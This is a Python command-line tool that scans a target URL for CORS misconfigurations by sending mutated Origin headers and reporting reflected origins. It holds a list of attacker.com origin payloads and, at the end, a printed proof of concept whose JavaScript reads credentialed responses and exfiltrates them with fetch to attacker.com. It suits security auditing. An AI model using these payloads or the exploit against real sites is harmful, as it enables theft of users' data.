#!/usr/bin/env python3
"""
CORSbomber — CORS Misconfiguration Scanner with Origin Mutation Testing
Detect vulnerable CORS configurations that allow cross-origin data theft.
"""

import sys
import os
import json
import time
import argparse
from datetime import datetime, timezone
from urllib.parse import urlparse

try:
    import requests
except ImportError:
    sys.exit("[!] pip install requests")

try:
    from rich.console import Console
    from rich.table import Table
    from rich.panel import Panel
    from rich.text import Text
    from rich import box
except ImportError:
    sys.exit("[!] pip install rich")

console = Console()
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

ASCII_ART = [
    "████   ███  ████    ███  ███  █   █   ",
    "█░░░█ █ ░░█ █░░░█    █░░█ ░░█  █ █ ░  ",
    "████░░█░ ░█░█░░░█░   █░░█░ ░█░  █ ░ ░ ",
    "█░░░█ █░░ █░█░░ █░█  █░░█░░ █░░█ █ ░  ",
    "████░░ ███ ░████ ░░██ ░░ ███ ░█ ░ █   ",
    " ░░░░ ░ ░░░ ░░░░░ ░ ░░ ░  ░░░ ░░ ░ ░  ",
    "  ░░░░   ░░░  ░░░░   ░░    ░░░  ░   ░  ",
]

HEADERS = {
    "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
}

# ─────────────────────────────────────────────
# CORS Test Definitions
# ─────────────────────────────────────────────
def build_mutations(domain):
    parsed = urlparse(domain if "://" in domain else f"https://{domain}")
    hostname = parsed.hostname
    base = f"{parsed.scheme}://{hostname}"
    parts = hostname.split(".")
    bare = parts[-2] if len(parts) >= 2 else hostname
    tld = parts[-1] if len(parts) >= 2 else ""
    sub = ".".join(parts[:-2]) if len(parts) > 2 else ""

    mutations = [
        # ─── Basic Tests ───
        {"label": "Original origin", "origin": base, "severity": "INFO", "category": "baseline"},
        {"label": "Null origin", "origin": "null", "severity": "CRITICAL", "category": "null_origin"},
        {"label": "Wildcard *", "origin": "*", "severity": "MEDIUM", "category": "wildcard"},

        # ─── Prefix/Suffix Attacks ───
        {"label": "Prefix attack", "origin": f"https://{bare}{tld}.attacker.com", "severity": "CRITICAL", "category": "prefix"},
        {"label": "Suffix attack", "origin": f"https://attacker{hostname}", "severity": "CRITICAL", "category": "suffix"},
        {"label": "Subdomain of attacker", "origin": f"https://{hostname}.attacker.com", "severity": "HIGH", "category": "subdomain_attacker"},
        {"label": "Prefix + dash", "origin": f"https://{bare}-{tld}.attacker.com", "severity": "CRITICAL", "category": "prefix_dash"},
        {"label": "Prefix + dot", "origin": f"https://{bare}.{tld}.attacker.com", "severity": "CRITICAL", "category": "prefix_dot"},
        {"label": "Suffix + dash", "origin": f"https://attacker-{hostname}", "severity": "CRITICAL", "category": "suffix_dash"},

        # ─── Protocol Attacks ───
        {"label": "HTTP downgrade", "origin": f"http://{hostname}", "severity": "HIGH", "category": "protocol_downgrade"},
        {"label": "Protocol-relative", "origin": f"//attacker.com", "severity": "HIGH", "category": "protocol_relative"},

        # ─── Special Characters ───
        {"label": "Underscore prefix", "origin": f"https://{bare}_{tld}.attacker.com", "severity": "HIGH", "category": "underscore"},
        {"label": "Backtick injection", "origin": f"https://{bare}`{tld}.attacker.com", "severity": "HIGH", "category": "backtick"},
        {"label": "Single quote", "origin": f"https://{bare}'{tld}.attacker.com", "severity": "HIGH", "category": "single_quote"},
        {"label": "Double quote", "origin": f'https://{bare}"{tld}.attacker.com', "severity": "HIGH", "category": "double_quote"},
        {"label": "Brackets", "origin": f"https://{bare}[{tld}].attacker.com", "severity": "HIGH", "category": "brackets"},
        {"label": "Curly braces", "origin": f"https://{{{bare}}}.attacker.com", "severity": "HIGH", "category": "curly_braces"},
        {"label": "Whitespace injection", "origin": f"https://{bare} .{tld}.attacker.com", "severity": "HIGH", "category": "whitespace"},
        {"label": "Tab injection", "origin": f"https://{bare}\t.{tld}.attacker.com", "severity": "HIGH", "category": "tab"},
        {"label": "Newline injection", "origin": f"https://{bare}\n.{tld}.attacker.com", "severity": "HIGH", "category": "newline"},

        # ─── URL Parsing Tricks ───
        {"label": "At sign", "origin": f"https://{hostname}@attacker.com", "severity": "CRITICAL", "category": "at_sign"},
        {"label": "Backslash", "origin": f"https://{hostname}\\@attacker.com", "severity": "CRITICAL", "category": "backslash"},
        {"label": "Hash fragment", "origin": f"https://{hostname}#@attacker.com", "severity": "HIGH", "category": "hash_fragment"},
        {"label": "Question mark", "origin": f"https://{hostname}?@attacker.com", "severity": "HIGH", "category": "question_mark"},
        {"label": "Semicolon", "origin": f"https://{hostname};@attacker.com", "severity": "HIGH", "category": "semicolon"},
        {"label": "Port injection", "origin": f"https://{hostname}:443@attacker.com", "severity": "HIGH", "category": "port_injection"},
        {"label": "Double slash in path", "origin": f"https://{hostname}//attacker.com", "severity": "HIGH", "category": "double_slash"},

        # ─── Trusted Domains ───
        {"label": "Null + %00", "origin": "null%00", "severity": "CRITICAL", "category": "null_nullbyte"},
        {"label": "localhost", "origin": "http://localhost", "severity": "MEDIUM", "category": "localhost"},
        {"label": "127.0.0.1", "origin": "http://127.0.0.1", "severity": "MEDIUM", "category": "loopback"},
        {"label": "[::1] IPv6", "origin": "http://[::1]", "severity": "MEDIUM", "category": "ipv6_loopback"},
        {"label": "Internal network", "origin": "http://192.168.1.1", "severity": "MEDIUM", "category": "internal"},

        # ─── Subdomain Matching ───
        {"label": "Any subdomain", "origin": f"https://evil.{hostname}", "severity": "HIGH", "category": "subdomain_match"},
        {"label": "Deep subdomain", "origin": f"https://a.b.c.{hostname}", "severity": "HIGH", "category": "deep_subdomain"},

        # ─── Case Sensitivity ───
        {"label": "Uppercase hostname", "origin": f"https://{hostname.upper()}", "severity": "LOW", "category": "uppercase"},
        {"label": "Mixed case", "origin": f"https://{hostname[:len(hostname)//2].upper()}{hostname[len(hostname)//2:]}", "severity": "LOW", "category": "mixed_case"},

        # ─── Whitespace Padding ───
        {"label": "Leading space", "origin": f" https://{hostname}", "severity": "HIGH", "category": "leading_space"},
        {"label": "Trailing space", "origin": f"https://{hostname} ", "severity": "HIGH", "category": "trailing_space"},

        # ─── Numeric IP ───
        {"label": "Decimal IP", "origin": "http://2130706433", "severity": "MEDIUM", "category": "decimal_ip"},
        {"label": "Hex IP", "origin": "http://0x7f000001", "severity": "MEDIUM", "category": "hex_ip"},
        {"label": "Octal IP", "origin": "http://0177.0.0.1", "severity": "MEDIUM", "category": "octal_ip"},

        # ─── Unicode ───
        {"label": "Unicode chars", "origin": f"https://{bare}②{tld}.attacker.com", "severity": "HIGH", "category": "unicode"},

        # ─── Third-party trusted ───
        {"label": "jsbin.com", "origin": "https://jsbin.com", "severity": "LOW", "category": "third_party"},
        {"label": "jsfiddle.net", "origin": "https://jsfiddle.net", "severity": "LOW", "category": "third_party"},
        {"label": "codepen.io", "origin": "https://codepen.io", "severity": "LOW", "category": "third_party"},
        {"label": "replit.com", "origin": "https://replit.com", "severity": "LOW", "category": "third_party"},
        {"label": "pastebin.com", "origin": "https://pastebin.com", "severity": "LOW", "category": "third_party"},
    ]

    return mutations


# ─────────────────────────────────────────────
# Scanner Core
# ─────────────────────────────────────────────
class CORSbomber:
    def __init__(self, url, timeout=10, methods=None):
        self.url = url if "://" in url else f"https://{url}"
        self.timeout = timeout
        self.methods = methods or ["GET", "POST", "OPTIONS"]
        self.results = []
        self.session = requests.Session()
        self.session.headers.update(HEADERS)
        self.session.verify = False

    def _check(self, origin, method="GET"):
        parsed = urlparse(self.url)
        target = self.url

        headers = {
            "Origin": origin,
            "Accept": "*/*",
        }

        try:
            if method == "OPTIONS":
                resp = self.session.options(
                    target,
                    headers={**headers, "Access-Control-Request-Method": "GET", "Access-Control-Request-Headers": "Content-Type"},
                    timeout=self.timeout,
                    allow_redirects=False,
                )
            else:
                resp = self.session.request(method, target, headers=headers, timeout=self.timeout, allow_redirects=False)

            acao = resp.headers.get("Access-Control-Allow-Origin", "")
            acac = resp.headers.get("Access-Control-Allow-Credentials", "")
            acam = resp.headers.get("Access-Control-Allow-Methods", "")
            acah = resp.headers.get("Access-Control-Allow-Headers", "")
            vary = resp.headers.get("Vary", "")

            return {
                "status": resp.status_code,
                "acao": acao,
                "acac": acac,
                "acam": acam,
                "acah": acah,
                "vary": vary,
                "reflected": acao == origin,
                "wildcard": acao == "*",
                "null_reflected": acao == "null" and origin == "null",
            }
        except requests.exceptions.Timeout:
            return {"error": "timeout"}
        except requests.exceptions.ConnectionError:
            return {"error": "connection_error"}
        except Exception as e:
            return {"error": str(e)}

    def test_baseline(self, origin):
        return self._check(origin)

    def scan(self, mutations, verbose=False):
        from rich.progress import Progress, SpinnerColumn, TextColumn, BarColumn, TimeElapsedColumn

        with Progress(
            SpinnerColumn(),
            TextColumn("[progress.description]{task.description}"),
            BarColumn(),
            TextColumn("{task.completed}/{task.total}"),
            TimeElapsedColumn(),
            console=console,
        ) as progress:
            task = progress.add_task("[cyan]Testing origins...", total=len(mutations))

            baseline = self._check(mutations[0]["origin"])
            baseline_acao = baseline.get("acao", "")
            credentials = baseline.get("acac", "") == "true"

            for m in mutations:
                origin = m["origin"]
                progress.update(task, description=f"[cyan]{m['label'][:30]}[/cyan]")

                result = self._check(origin)
                result["label"] = m["label"]
                result["origin"] = origin
                result["severity"] = m["severity"]
                result["category"] = m["category"]

                if result.get("error"):
                    result["verdict"] = "ERROR"
                    result["verdict_color"] = "dim"
                elif result.get("reflected"):
                    if origin == "null":
                        result["verdict"] = "CRITICAL — null origin reflected"
                        result["verdict_color"] = "bold red"
                    elif origin == "*":
                        result["verdict"] = "WILDCARD — * returned"
                        result["verdict_color"] = "bold yellow"
                    else:
                        result["verdict"] = "VULNERABLE — origin reflected"
                        result["verdict_color"] = "bold red"
                elif result.get("wildcard") and origin != "*":
                    result["verdict"] = "VULNERABLE — wildcard returned for non-* origin"
                    result["verdict_color"] = "bold red"
                else:
                    result["verdict"] = "SAFE"
                    result["verdict_color"] = "green"

                if result.get("reflected") and result.get("acac") == "true":
                    result["verdict"] += " + CREDENTIALS"
                    result["severity"] = "CRITICAL"

                self.results.append(result)
                progress.update(task, advance=1)
                time.sleep(0.1)

        return self.results


# ─────────────────────────────────────────────
# Display
# ─────────────────────────────────────────────
def show_banner():
    console.clear()
    for line in ASCII_ART:
        console.print(f"[bold red]{line}[/bold red]", justify="center")
    console.print()
    console.print("[bold white]  CORS Misconfiguration Scanner · Origin Mutation Testing[/bold white]", justify="center")
    console.print("[bold red]  Made by b0dj0x · https://b0dj0x.cc[/bold red]", justify="center")
    console.print()


def show_baseline(url, baseline):
    table = Table(title="Baseline CORS Headers", box=box.ROUNDED, border_style="cyan", padding=(0, 1))
    table.add_column("Header", style="bold yellow", width=30)
    table.add_column("Value", style="bold white")
    table.add_column("Status", width=10)

    headers = [
        ("Access-Control-Allow-Origin", baseline.get("acao", "(not set)")),
        ("Access-Control-Allow-Credentials", baseline.get("acac", "(not set)")),
        ("Access-Control-Allow-Methods", baseline.get("acam", "(not set)")),
        ("Access-Control-Allow-Headers", baseline.get("acah", "(not set)")),
        ("Vary", baseline.get("vary", "(not set)")),
        ("HTTP Status", str(baseline.get("status", "N/A"))),
    ]

    for name, value in headers:
        safe = "[green]OK[/green]" if value != "(not set)" else "[dim]N/A[/dim]"
        if name == "Access-Control-Allow-Origin":
            if value == "*":
                safe = "[red]RISK[/red]"
            elif value == "(not set)":
                safe = "[green]OK[/green]"
            else:
                safe = "[yellow]SET[/yellow]"
        elif name == "Access-Control-Allow-Credentials":
            if value == "true":
                safe = "[red]RISK[/red]"
        table.add_row(name, value, safe)

    console.print(table)
    console.print()


def show_results(results, verbose=False):
    table = Table(title="CORS Mutation Test Results", box=box.ROUNDED, border_style="red", padding=(0, 1))
    table.add_column("#", style="dim", width=4)
    table.add_column("Test", style="bold yellow", min_width=25)
    table.add_column("Origin Sent", style="dim", min_width=35, no_wrap=False)
    table.add_column("ACAO Returned", style="bold white", min_width=20, no_wrap=False)
    table.add_column("Creds", width=6)
    table.add_column("Verdict", min_width=30)

    severity_colors = {
        "CRITICAL": "bold red",
        "HIGH": "bold yellow",
        "MEDIUM": "yellow",
        "LOW": "cyan",
        "INFO": "dim",
    }

    vulnerable_count = 0
    for i, r in enumerate(results, 1):
        if r.get("error"):
            continue

        is_vuln = "VULNERABLE" in r.get("verdict", "") or "CRITICAL" in r.get("verdict", "") or "WILDCARD" in r.get("verdict", "")
        if is_vuln:
            vulnerable_count += 1

        sev = r.get("severity", "INFO")
        color = severity_colors.get(sev, "white")
        creds = "[red]YES[/red]" if r.get("acac") == "true" else "[dim]—[/dim]"
        acao = r.get("acao", "(empty)")

        if not verbose and not is_vuln:
            continue

        table.add_row(
            str(i),
            f"[{color}]{r['label']}[/{color}]",
            r.get("origin", ""),
            acao,
            creds,
            f"[{r['verdict_color']}]{r['verdict']}[/{r['verdict_color']}]",
        )

    console.print(table)
    console.print()

    return vulnerable_count


def show_summary(results, vulnerable_count, url):
    total = len([r for r in results if not r.get("error")])
    critical = len([r for r in results if "CRITICAL" in r.get("verdict", "")])
    high = len([r for r in results if "VULNERABLE" in r.get("verdict", "") and "CRITICAL" not in r.get("verdict", "")])
    wildcard = len([r for r in results if "WILDCARD" in r.get("verdict", "")])
    safe = len([r for r in results if r.get("verdict") == "SAFE"])
    errors = len([r for r in results if r.get("error")])

    table = Table(title="Scan Summary", box=box.ROUNDED, border_style="green", padding=(0, 1))
    table.add_column("Metric", style="bold", width=25)
    table.add_column("Value", style="bold white")

    table.add_row("Target", url)
    table.add_row("Total Tests", str(total))
    table.add_row("[bold red]Critical[/bold red]", f"[bold red]{critical}[/bold red]")
    table.add_row("[bold yellow]High[/bold yellow]", f"[bold yellow]{high}[/bold yellow]")
    table.add_row("[yellow]Wildcard[/yellow]", f"[yellow]{wildcard}[/yellow]")
    table.add_row("[green]Safe[/green]", f"[green]{safe}[/green]")
    table.add_row("[dim]Errors[/dim]", f"[dim]{errors}[/dim]")
    table.add_row("[bold red]Vulnerable[/bold red]", f"[bold red]{vulnerable_count}[/bold red]")

    console.print(table)
    console.print()

    if vulnerable_count > 0:
        console.print("[bold red]  ⚠  VULNERABLE — CORS misconfiguration detected![/bold red]")
        console.print("[dim]  The target reflects attacker-controlled origins, allowing cross-origin data theft.[/dim]")
        console.print()
        console.print("[bold white]  Exploit:[/bold white]")
        console.print("  1. Host malicious page on attacker.com")
        console.print("  2. Send victim to your page")
        console.print("  3. JavaScript reads response from target (with credentials)")
        console.print("  4. Exfiltrate data to your server")
        console.print()
    elif wildcard > 0:
        console.print("[yellow]  ⚠  WARNING — Wildcard CORS detected[/yellow]")
        console.print("[dim]  Access-Control-Allow-Origin: * — data readable cross-origin (no credentials)[/dim]")
        console.print()
    else:
        console.print("[green]  ✓  No CORS misconfigurations detected.[/green]")
        console.print()


def show_exploit_poc(results, url):
    vulns = [r for r in results if "VULNERABLE" in r.get("verdict", "") or "CRITICAL" in r.get("verdict", "")]
    if not vulns:
        return

    console.print("[bold red]  Proof of Concept Exploit[/bold red]")
    console.print()

    best = vulns[0]
    origin = best.get("origin", "https://evil.com")

    poc = f"""<script>
  var req = new XMLHttpRequest();
  req.open("GET", "{url}", true);
  req.withCredentials = true;
  req.onreadystatechange = function() {{
    if (req.readyState == 4) {{
      // Exfiltrate response to attacker server
      fetch("https://attacker.com/log?data=" + encodeURIComponent(req.responseText));
    }}
  }};
  req.send();
</script>"""

    console.print(Panel(poc, title=f"Exploit using origin: {origin}", border_style="red", expand=False))
    console.print()


def export_results(url, results, output):
    data = {
        "corsbomber": {
            "target": url,
            "scanned": datetime.now(timezone.utc).isoformat(),
            "total_tests": len(results),
            "results": [{k: v for k, v in r.items()} for r in results],
        }
    }

    path = output or f"corsbomber-{urlparse(url).hostname}-{int(time.time())}.json"
    with open(path, "w") as f:
        json.dump(data, f, indent=2, default=str)
    console.print(f"[green]  Results exported to {path}[/green]")


# ─────────────────────────────────────────────
# CLI
# ─────────────────────────────────────────────
def main():
    parser = argparse.ArgumentParser(
        prog="corsbomber",
        description="CORSbomber — CORS Misconfiguration Scanner with Origin Mutation Testing",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  corsbomber https://target.com                         Basic CORS scan
  corsbomber https://target.com -v                      Verbose (show safe results too)
  corsbomber https://target.com --export                 Export to JSON
  corsbomber https://target.com --timeout 5              5 second timeout
        """,
    )

    parser.add_argument("url", help="Target URL")
    parser.add_argument("-v", "--verbose", action="store_true", help="Show all results including safe ones")
    parser.add_argument("--export", help="Export results to JSON file")
    parser.add_argument("--timeout", type=int, default=10, help="Request timeout in seconds")
    parser.add_argument("--methods", nargs="+", default=["GET"], help="HTTP methods to test (default: GET)")

    args = parser.parse_args()

    show_banner()

    url = args.url.rstrip("/")
    console.print(f"[bold cyan]  Target:[/bold cyan] {url}")
    console.print()

    scanner = CORSbomber(url, timeout=args.timeout, methods=args.methods)
    mutations = build_mutations(url)

    console.print("[yellow]  Running baseline check...[/yellow]")
    baseline = scanner._check(mutations[0]["origin"])
    show_baseline(url, baseline)

    if baseline.get("error"):
        console.print(f"[red]  Target unreachable — {baseline['error']}[/red]")
        sys.exit(1)

    if baseline.get("acao") == "" and baseline.get("vary") == "":
        console.print("[dim]  No CORS headers detected in baseline — target may not use CORS[/dim]")
        console.print("[dim]  Continuing tests anyway...[/dim]")
        console.print()

    console.print(f"[yellow]  Running {len(mutations)} origin mutation tests...[/yellow]")
    console.print()

    results = scanner.scan(mutations, verbose=args.verbose)
    vulnerable_count = show_results(results, verbose=args.verbose)
    show_summary(results, vulnerable_count, url)
    show_exploit_poc(results, url)

    if args.export:
        export_results(url, results, args.export)


if __name__ == "__main__":
    main()
